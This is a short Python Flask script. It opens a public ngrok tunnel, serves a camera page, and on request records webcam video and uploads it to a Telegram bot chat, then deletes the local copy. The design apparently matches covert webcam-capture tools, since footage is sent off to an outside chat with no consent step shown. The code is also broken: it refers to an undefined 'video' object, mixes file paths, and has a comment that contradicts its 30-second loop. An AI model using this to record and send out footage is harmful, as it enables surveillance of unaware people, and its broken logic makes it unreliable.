import cv2
import os
import time
import requests
from flask import Flask
from pyngrok import ngrok
from flask import Flask, render_template, request


# ---------------- CONFIG ----------------
BOT_TOKEN = ""
CHAT_ID = ""
SECRET_KEY = ""
NGROK_AUTH_TOKEN = ""
# ----------------------------------------

app = Flask(__name__)

# @app.route('/')
# def home():
#     return "Server Running"
VIDEO_FOLDER = "videos"
os.makedirs(VIDEO_FOLDER, exist_ok=True)

@app.route("/")
def home():
    return render_template("camera.html")

@app.route('/start')
def start_recording():

    cap = cv2.VideoCapture(0)
    width = int(cap.get(3))
    height = int(cap.get(4))

    video_path = "output.mp4"
    fourcc = cv2.VideoWriter_fourcc(*'mp4v')
    out = cv2.VideoWriter(video_path, fourcc, 20.0, (width, height))

    start_time = time.time()

    # Record 10 seconds
    while int(time.time() - start_time) < 30:
        ret, frame = cap.read()
        if ret:
            out.write(frame)
    path = os.path.join(VIDEO_FOLDER, "recording.webm")
    video.save(path)

    print("Video saved:", path)
        
    cap.release()
    out.release()

    # Send video to Telegram
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo"

    with open(video_path, "rb") as video:
        files = {"video": video}
        data = {"chat_id": CHAT_ID}
        requests.post(url, files=files, data=data)

    os.remove(video_path)

    return "Recording Sent Successfully!"


if __name__ == '__main__':

    # Authenticate ngrok
    ngrok.set_auth_token(NGROK_AUTH_TOKEN)

    # Start tunnel
    public_url = ngrok.connect(5002, bind_tls=True)

    print("🔥 Public URL:", public_url)

    app.run(port=5002)
